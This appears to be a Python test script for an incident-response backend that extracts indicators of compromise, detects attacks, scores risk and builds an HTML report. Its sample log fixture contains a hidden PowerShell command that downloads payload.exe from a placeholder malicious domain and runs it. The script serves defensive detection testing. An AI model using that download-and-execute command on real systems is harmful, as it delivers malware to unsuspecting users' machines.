"""Test Python backend IOC extraction and report generation directly."""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from backend_python.ioc_extractor import extract_iocs
from backend_python.report_generator import generate_html_report
from backend_python.log_parser import parse_and_normalize_logs
from backend_python.attack_detection import run_attack_detection_and_mitre
from backend_python.risk_scoring import calculate_risk_score, get_severity_max

RAW_LOGS = '''2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'"
2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" CreationTime="2026-07-19T08:30:45Z"
2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"'''

print("=== 1. Extract IOCs ===")
iocs = extract_iocs(RAW_LOGS)
print(f"Extracted {len(iocs)} IOCs:")
for ioc in iocs:
    print(f"  {ioc['type']}: {ioc['value']}")

print("\n=== 2. Parse logs ===")
parsed = parse_and_normalize_logs(RAW_LOGS)
print(f"Parsed {len(parsed)} log lines")

print("\n=== 3. Attack detection ===")
alerts, mappings = run_attack_detection_and_mitre(parsed)
print(f"Alerts: {len(alerts)}, MITRE mappings: {len(mappings)}")

print("\n=== 4. Risk score ===")
max_sev = get_severity_max(alerts)
score = calculate_risk_score(max_sev, [], len(alerts))
print(f"Severity: {max_sev}, Risk: {score}")

print("\n=== 5. Generate HTML report (with IOCs as enriched dicts) ===")
# Simulate enriched IOCs
enriched = [
    {"type": "IP", "value": "185.220.101.5", "source": "AbuseIPDB", "reputation": "malicious", "findings": "Tor exit node."},
    {"type": "Domain", "value": "malicious-domain.com", "source": "VirusTotal", "reputation": "malicious", "findings": "C2 server."},
    {"type": "URL", "value": "http://malicious-domain.com/payload.exe", "source": "URLScan", "reputation": "malicious", "findings": "Dropper."},
]
incident = {
    "id": "INC-2026-TEST1",
    "title": "Test Incident",
    "rawLogs": RAW_LOGS,
    "riskScore": 90,
    "iocs": enriched,
    "mitreMappings": mappings,
    "timeline": [],
    "triageDetails": {"severity": "CRITICAL", "reportDate": "2026-07-19"},
}
html = generate_html_report(incident)
print(f"HTML length: {len(html)} chars")
# Check section 2 exists and has IOC rows
assert "2. Threat Intelligence Indicators (IOCs)" in html, "Section 2 heading missing!"
assert "185.220.101.5" in html, "IP IOC missing from report!"
row_count = html.count("<tr>")
print(f"Total table rows: {row_count}")
# Count open/closed divs
open_divs = html.count("<div")
close_divs = html.count("</div>")
print(f"Open <div>: {open_divs}, Close </div>: {close_divs}, Balanced: {open_divs == close_divs}")

# Search for section 2 content
idx = html.find("2. Threat Intelligence Indicators")
sect2 = html[idx:idx+800]
print("\nSection 2 excerpt:")
print(sect2)

print("\n=== RESULT: If no assertion errors, Python IOC extraction + report works ===")

